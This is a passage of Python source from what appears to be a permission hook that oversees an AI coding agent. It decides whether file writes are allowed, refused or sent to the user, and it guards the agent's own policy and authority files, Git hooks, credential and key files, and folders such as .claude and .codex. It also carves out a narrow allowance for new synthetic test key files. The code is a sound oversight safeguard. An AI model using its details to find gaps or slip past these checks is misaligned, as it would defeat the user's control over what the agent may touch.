            return False
        try:
            info = resolved.stat()
            return stat.S_ISREG(info.st_mode) and info.st_nlink == 1
        except FileNotFoundError:
            return True
    except (OSError, RuntimeError, ValueError):
        return False


TEST_FIXTURE = re.compile(r"tests/(?:[a-zA-Z0-9_-]+/)*[a-zA-Z0-9_-]+[.]key")
# the one shell step that creates such a fixture: `touch F`, `> F`, `: > F`, `echo words > F` (plain words, one step)
_FIXTURE_WORD = r"""(?:'[A-Za-z0-9 _.-]*'|"[A-Za-z0-9 _.-]*"|[A-Za-z0-9_.-]+)"""
FIXTURE_COMMAND = re.compile(r"(?:touch\s+|(?::\s*)?>\s*|(?:echo|printf)(?:\s+" + _FIXTURE_WORD + r")?\s*>\s*)"
                             r"(?P<path>tests/(?:[a-zA-Z0-9_-]+/)*[a-zA-Z0-9_-]+[.]key)")


def _new_test_fixture(cwd: str, relative: str, path: str = "") -> bool:
    """relative (a path inside cwd) names a synthetic key fixture that does not exist yet: under tests/, in a folder that
    exists, no symlink on the way, none of the protected folders in its real path. path: how the caller spelled it."""
    if not cwd or not TEST_FIXTURE.fullmatch(relative):
        return False
    fixture = pathlib.Path(cwd) / (path or relative)
    try:
        return (fixture.parent.is_dir() and fixture.absolute() == fixture.resolve()
                and not fixture.is_symlink() and not fixture.exists()
                and not set(part.lower() for part in fixture.resolve().parts)
                & (KEY_DIRS | {".claude", ".codex", ".config", ".env"}))
    except (OSError, RuntimeError):
        return False


def new_fixture_command(command: str, cwd: str) -> bool:
    """The command is one plain step that creates a new synthetic tests/**/NAME.key under cwd (the thread's folder):
    it exposes no credential, so naming the key file is no reason for a card."""
    m = FIXTURE_COMMAND.fullmatch((command or "").strip())
    return m is not None and _new_test_fixture(cwd, m.group("path"))


def file_verdict(tool: str, inp: Any, cwd: str, data_folder: str = "") -> Verdict:
    """Classify a file mutation without interpreting its content as a shell command.

    Check both the spelling and resolved target, so symlinks cannot escape the folder or
    hide a never-touch/protected path. Refusals never qualify for the hook's approval peek.
    """
    path = inp.get(FILE_TOOLS[tool]) if isinstance(inp, dict) else None
    if not isinstance(path, str) or not path.strip() or not cwd:
        return Verdict("user", ["flagged-step"], "the file tool has no readable path or working folder")
    pol = load()
    hit = never_hit(pol.get("never_touch") or [], path, cwd)
    if hit:
        return Verdict("refuse", ["never-touch"], f"{hit['glob']} is on the user's never-touch list")
    if pol.get("suspended") or pol.get("problems"):
        # policy.json can't be read or is invalid: with no last valid one its never-touch list may be gone with it, and
        # a kept last valid one may not be what the user meant now. Fail closed: no write is the thread's own work
        # until it is fixed (the never-touch refusal above still names a listed path)
        return Verdict("refuse", ["flagged-step"], "Fix the invalid policy before changing files.")
    # A Windows drive is absolute policy context, even on a host that cannot resolve it.
    # Do not let pathlib reinterpret it as a child of the local board data directory.
    if os.name != "nt" and _DRIVE.match(_unquote(path.strip())):
        return Verdict("user", ["flagged-step"], "the Windows file path cannot be resolved on this host")
    forms = never_forms(path, cwd)
    default_data = str(_USER_CONFIG_BASE) if IS_PACKAGED_INSTALL else str(HERE / "data")
    data_folder = data_folder or os.environ.get("BOARD_DATA") or default_data
    data_roots = never_forms(data_folder)
    rights_paths: list[pathlib.Path] = [
        POLICY_FILE,
        _USER_CONFIG_BASE / "policy.json",
        _USER_CONFIG_BASE / "authority.md",
        _USER_CONFIG_BASE / "board-settings.json",
        HERE / "policy.json",
        HERE / "authority.md",
        HERE / "board-settings.json",
    ]
    for env_var in ("BOARD_SETTINGS", "BOARD_AUTHORITY"):
        val = os.environ.get(env_var) or ""
        if val:
            rights_paths.append(pathlib.Path(val))
    pfile = os.environ.get("BOARD_POLICY") or ""
    if pfile and pfile not in PRESETS:
        rights_paths.append(pathlib.Path(pfile))
    cfg_mod = sys.modules.get("board.config")
    if cfg_mod is not None:
        for attr in ("SETTINGS_FILE", "AUTHORITY_FILE"):
            p = getattr(cfg_mod, attr, None)
            if isinstance(p, (str, os.PathLike)):
                rights_paths.append(pathlib.Path(p))
    rights = {f for rp in rights_paths for f in never_forms(str(rp))}
    # Normalizing traversal can put both target spellings outside the data folder.
    checked = forms + never_forms(cwd) if ".." in path.replace("\\", "/").split("/") else forms
    if any(f == data or f.startswith(data.rstrip("/") + "/") for data in data_roots for f in checked):
        if not _workspace_write(path, cwd, data_folder):
            return Verdict("refuse", ["machine-setup"], "the board's live data is protected")
    if any(f in rights or re.search(r"(?:^|/)\.git/(?:config$|hooks(?:/|$))", f) for f in forms):
        return Verdict("user", ["machine-setup"], "the file is protected board rights or Git setup")
    if not inside_folder(path, cwd) or not forms:
        return Verdict("user", ["flagged-step"], "the file is outside the thread's folder")
    # Compare like spellings: Windows short names and a symlinked cwd can differ from their
    # resolved names. A lexical target belongs under the lexical cwd, a real target under the real cwd.
    relative_forms = []
    for resolve in (True, False):
        target = never_spelled(path, cwd, resolve=resolve)
        base = never_spelled(cwd, resolve=resolve)
        if target != base and not target.startswith(base.rstrip("/") + "/"):
            return Verdict("user", ["flagged-step"], "the file is outside the thread's folder")
        relative_forms.append(posixpath.relpath(target, base))
    # A new synthetic fixture cannot expose an existing credential. Keep reads,
    # edits, links and protected parent directories under the ordinary rules.
    if (tool == "Write" and ".." not in path.replace("\\", "/").split("/") and relative_forms[0] == relative_forms[1]
            and _new_test_fixture(cwd, relative_forms[0], path)):
        return Verdict("allow", ["local-work"], "new local test fixture", True)
    if any(_dotfile(f) or file_names_keys(f) for f in relative_forms):
        return Verdict("user", ["flagged-step"], "the file is a protected dotfile or credential file")
    return Verdict("allow", ["local-work"], "work in the thread's own folder", True)
